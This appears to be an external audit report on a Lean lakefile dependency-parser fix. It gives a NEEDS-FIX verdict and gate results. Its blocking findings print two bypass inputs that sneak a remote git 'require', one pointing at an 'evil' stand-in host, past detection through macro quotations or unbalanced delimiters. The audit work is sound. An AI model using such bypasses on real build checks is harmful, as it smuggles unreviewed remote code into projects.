# Cross-Architecture External Audit Report — `AUDIT-ALETHEIA-ISSUE122-EXT` (`Foundation-0/aletheia` `#122` Fix `@ cd60c5ba`)

- **Audit ID / Queue Item:** `AUDIT-ALETHEIA-ISSUE122-EXT` (`#3774`, `#3776`)
- **Repository / Commit:** `Foundation-0/aletheia` (`isPrivate == false`), local branch `fix/issue-122-lakefile-unmanifested-require` @ `cd60c5baf545b2823f2894f2e918513ac0d4d984` (`3` files changed, `+1154 / -12`)
- **Timestamp (UTC):** `2026-11-26T13:38:00Z`
- **External Collaborators & Verification Provenance (recorded externally per SOP-11, zero model identity inside prompts):**
  1. `claude 2.1.332` (`-p --model sonnet --tools "" --permission-mode plan`) reviewing full verbatim `git diff HEAD~1` -> **`NEEDS-FIX`**
  2. **Router + Lean 4.36.0 Official Source & Live Reproduction Verification:**
     - Reproduced `B1` & `B2` bypasses directly against `/dev/shm/cr_aletheia122/aletheia/lean_r13b.py` (`parse_lakefile_lean_requires`),
     - Independently checked official Lean 4.36.0 `Lake/DSL/Syntax.lean:158-188` and `Lake/DSL/Require.lean:55-67` on disk, settling `B3` (multi-spec `require`) as non-applicable in Lean 4.36.0 while confirming `B1`/`B2`/`N2`,
     - Verified `tests/run_all.py` (`259` tests OK, `13/13` self-check, `0` bare asserts), `aletheia mutate aletheia/lean_r13b.py --work-root . --add-cwd` (`39/39 = 100.0%` KILLED, `0` survived, incl. `M039`), `audit-check` (`0` findings), and live `git merge-tree --write-tree` (`RC=0` against both `origin/main` `924adca4...` and `origin/pr-120` `1458612a...`).

---

## 1. Overall Verdict: **NEEDS-FIX** — Two confirmed blocking bypasses (`B1`, `B2`) in `parse_lakefile_lean_requires` reproduced live

### Blocking Findings (Reproduced Live in `/dev/shm/cr_aletheia122`)

1. **BLOCKING (`B1`) — Macro / Syntax-Quotation / Elaborator `require` & Metaprogramming Bypass in `parse_lakefile_lean_requires`:**
   - **Mechanism:** `parse_lakefile_lean_requires` only scans for `require` when `paren_d == 0 and brack_d == 0 and brace_d == 0`, so any `` `(require evil ...) `` inside parentheses/syntax quotations is skipped, AND Lakefile build-time metaprogramming commands (`macro`, `macro_rules`, `elab`, `elab_rules`, `syntax`, `notation`, `run_cmd`, `run_elab`, `initialize`, `builtin_initialize`) are not blocked.
   - **Verified Live Reproduction:** Passing:
     ```lean
     import Lake
     open Lake DSL
     macro "mydep" : command => `(require mathlib from git "https://example.invalid/m")
     mydep
     ```
     to `parse_lakefile_lean_requires(...)` returned `{'valid': True, 'requires': [], 'findings': []}`.
   - **Fix:** Fail closed (`LEAN4_LAKEFILE_INVALID` or dedicated metaprogramming finding) on build-time extension commands (`macro`, `macro_rules`, `elab`, `elab_rules`, `syntax`, `run_cmd`, `run_elab`, `initialize`, `builtin_initialize`) inside `lakefile.lean`, and add negative regression tests in `tests/test_lean_r13b_r5.py`.

2. **BLOCKING (`B2`) — Unbalanced Delimiters Fail Open at EOF in `parse_lakefile_lean_requires`:**
   - **Mechanism:** Delimiter depth counters (`paren_d`, `brack_d`, `brace_d`) suppress `require` detection when non-zero, yet EOF never verifies `paren_d == 0 and brack_d == 0 and brace_d == 0`. Furthermore, closing interpolation `}` tokenization is asymmetric with `{`.
   - **Verified Live Reproduction:** Passing:
     ```lean
     def helper := (1
     require evil from git "https://example.invalid/evil"
     ```
     to `parse_lakefile_lean_requires(...)` returned `{'valid': True, 'requires': [], 'findings': []}`.
   - **Fix:** Fail closed with `LEAN4_LAKEFILE_INVALID` whenever `paren_d != 0 or brack_d != 0 or brace_d != 0` at EOF, ensure brace symmetry around interpolations, and add `test_lean_r13b_r5.py` coverage.

### Official Lean 4.36.0 Grammar Resolution of `B3` + Non-Blocking Hardening Items
- **Confirmed Non-Issue (`B3` disproved via official Lean 4.36.0 source):** Reviewer raised whether Lake `require` allows comma-separated specs. Verified directly in `Lake/DSL/Syntax.lean:186-188` (`scoped syntax (name := requireDecl) (docComment)? "require " depSpec : command`) and `Lake/DSL/Require.lean:65` — Lake 4.36.0 accepts a single `depSpec` per `require` declaration. No multi-spec parser change needed.
- **`N1` (`tomllib` nested recursion DoS):** Catch `(tomllib.TOMLDecodeError, RecursionError, ValueError)` in `parse_lakefile_toml_requires`.
- **`N2` (UTF-8 BOM in `lakefile.toml` — reproduced live):** `b'\xef\xbb\xbfname = "Proj"\n'.decode("utf-8")` causes `parse_lakefile_toml_requires` to emit `LEAN4_LAKEFILE_INVALID` (`Invalid statement at line 1, column 1`); consider decoding `utf-8-sig` (or keep strict and document/test).
- **`N3` (`«require»` identifier false positive):** Guillemet-quoted `«require»` is an ordinary Lean identifier, not the `require` keyword (`Syntax.lean:187`); exclude `kind == "GUIL"` from matching keyword `require` (keep guillemets allowed on `depName` package names).
- **`N4` (Custom `foo!"...{..."` interpolation prefixes):** Reuse `extract_custom_lean4_interp_prefixes` or reject unknown `!` macros to prevent lexer desync.

---

## 2. Deterministic Gates & Verified Manifest

| Gate | Result |
|---|---|
| `python3 -I -B tests/run_all.py` (`/dev/shm` clone) | **`259 / 259 OK`**, R5 self-check `13/13 (100.0%)`, `0` bare asserts |
| `aletheia mutate aletheia/lean_r13b.py --work-root . --add-cwd` | **`39 / 39 = 100.0%` KILLED** (`0` survived, `truncated: False`) |
| `aletheia audit-check . --lean-audit --strict-ancestors --strict-unseeded` | **`PASS`** (`51` Lean files checked, `0` lean/ancestor/path findings) |
| Per-diff-file `aletheia audit-check <file> --safety-scan` | **`3 / 3 PASS`** (`0` safety findings across all 3 changed files) |
| Live `git merge-tree --write-tree` vs `origin/main` & `origin/pr-120` | **`2 / 2 RC=0`** (`924adca4...`, `1458612a...`) |

- **Reviewed 3-File SHA-256s (`cd60c5ba`):**
  - `aletheia/lean_r13b.py`: `041894c75e278d0977f08c43959525f54609c1a536bdf9fd2b94c2a6542a8910`
  - `aletheia/audit_check.py`: `ad8d25db72a2d93d91a4483877866de1fa3bf2adfdd4ce786607c910e27dfab1`
  - `tests/test_lean_r13b_r5.py`: `a9e5992e5af4652e7e8e7134bfa41d58eae3ede712c0c175e53069afd4cc0b45`
